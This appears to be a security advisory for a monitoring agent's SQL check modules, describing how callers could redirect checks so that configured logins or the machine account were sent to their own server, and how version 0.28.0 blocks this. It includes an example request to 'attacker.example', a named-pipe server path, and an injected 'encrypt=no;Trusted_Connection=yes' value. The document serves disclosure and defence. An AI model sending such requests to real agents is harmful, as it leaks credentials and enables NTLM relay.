---
title: "SQL checks could send the configured login, or the machine account, to a caller-chosen server"
fixed_in: 0.28.0
severity: "Medium (needs a caller allowed to run checks with arguments, and the module enabled)"
modules: [CheckMSSQL, CheckMySQL]
action: conditional
---
Every `check_mssql*` and `check_mysql*` command starts from the connection
configured under `/settings/mssql` or `/settings/mysql` and then applies the
request's connection options on top. `server=` / `host=` / `port=` (and, for
SQL Server, `driver=`, `connection-string=`, `trust-cert=` and `encrypt=`)
moved the destination or weakened how it is authenticated, while the
configured credentials stayed in place. Any principal allowed to run the
module's checks could therefore have the agent authenticate to a server of
its choosing:

```
GET /api/v1/queries/check_mssql/commands/execute?server=attacker.example
```

- **CheckMSSQL** with a configured `user` / `password` sent that SQL login
  in the TDS login to the named server. With none configured - the default -
  the connection uses Windows integrated authentication, so the agent
  authenticated as its own account (LocalSystem: the machine account) to the
  caller's host, which is an NTLM relay vector. `trust-cert` is on by default,
  so the server certificate was not validated either way.
- **CheckMySQL** sent the configured `user` / `password`, or the `[client]`
  credentials of the configured `defaults file`, to the named host.

Exploiting this needs a caller allowed to run checks with arguments: over
REST, an account whose role grants `queries.execute` - of the roles the agent
creates, `full`, `client` and `monitoring` do, `restricted` (checks without
arguments) does not - or, over NRPE, the non-default `allow arguments = true`.
The module has to be enabled, and beyond that CheckMSSQL's default
configuration is the exposed one: with no SQL login set it uses integrated
authentication, so no credential has to be configured for the machine account
to be sent. The SQL Server login and the CheckMySQL variants need credentials
an operator configured.

A request now either uses the configured connection or describes its own, and
the two never mix. The rules are about which options a request names, not
their values:

- **Configured connection.** A request that names none of the destination
  options connects as configured. It may choose the database, the timeouts,
  a SQL login of its own, and - with `target=<name>` - another server the
  operator listed under `[/settings/mssql/targets]` or
  `[/settings/mysql/targets]`. `user=` and `password=` go together - `user=`
  alone would have sent the configured password under another login name -
  and it may not select integrated authentication
  itself: an explicitly empty `user=` would have turned a configured SQL login
  into the agent's account on the configured server, running the caller's
  query (`check_mssql_query`) as the service.
- **The request's own connection.** Naming `server=`, `driver=`, `encrypt=` or
  `trust-cert=` (SQL Server) or `host=`, `port=` or `tls=` (MySQL) requires the
  request to name the server (`server=` / `host=`) and its own `user=` and
  `password=`, or it is refused before anything is contacted. Nothing
  credential-bearing is carried over: not the configured
  login, not integrated authentication (a SQL Server request must name a
  non-empty user), not a configured SQL Server `connection string`, not the
  MySQL `defaults file` or `socket`.
- **A request's own SQL Server is reached over TCP only.** A named pipe is SMB,
  and SMB authenticates as the agent's account whatever SQL login the request
  brought, so `server=np:\\attacker\pipe\sql\query` with a throwaway
  login would still have sent the machine account. The request's server must
  be plain `host`, `host\INSTANCE`, `host,port` (a name, an IPv4 address or a
  bracketed IPv6 address) - anything else, any protocol prefix or pipe path
  included, is refused rather than parsed - and it is reached over TCP
  (`tcp:` for the modern drivers, `Network=DBMSSOCN` for the legacy
  `SQL Server` driver). Servers the operator configured, the default and the
  targets, are used as written.
- **`connection-string` is no longer a request option.** A connection string
  picks its own authentication, `Trusted_Connection=yes` included, so it is
  configured only as `connection string` in `/settings/mssql`.

CheckMSSQL also validates the two connection values it does not brace-quote:
`encrypt` must be one of `yes`, `no`, `mandatory`, `optional` or `strict`, and
`driver` must not contain `;`, `{`, `}` or a control character. Either could
otherwise end its attribute and append its own - `encrypt=no;Trusted_Connection=yes`
would turn a request's own SQL login into integrated authentication as the
agent's account. Only values that are emitted are checked, so a leftover
`encrypt` is ignored under a configured connection string or the legacy driver.

CheckMSSQL also gains `trust server certificate` (default `true`, the previous
behaviour) and `encrypt` settings, so certificate validation for the
configured connection is set where that connection is.

**What to do:** a request that names its own server, port, driver or
transport option without its own `user=` and `password=` now fails, as do
`connection-string=`, an empty `user=`, and a named-pipe server. To reach
another server with the configured credentials, list it under
`[/settings/mssql/targets]` / `[/settings/mysql/targets]` and pass `target=`;
otherwise pass the credentials with the request. Where the SQL Server instance
has a certificate the agent trusts, set `trust server certificate = false`.
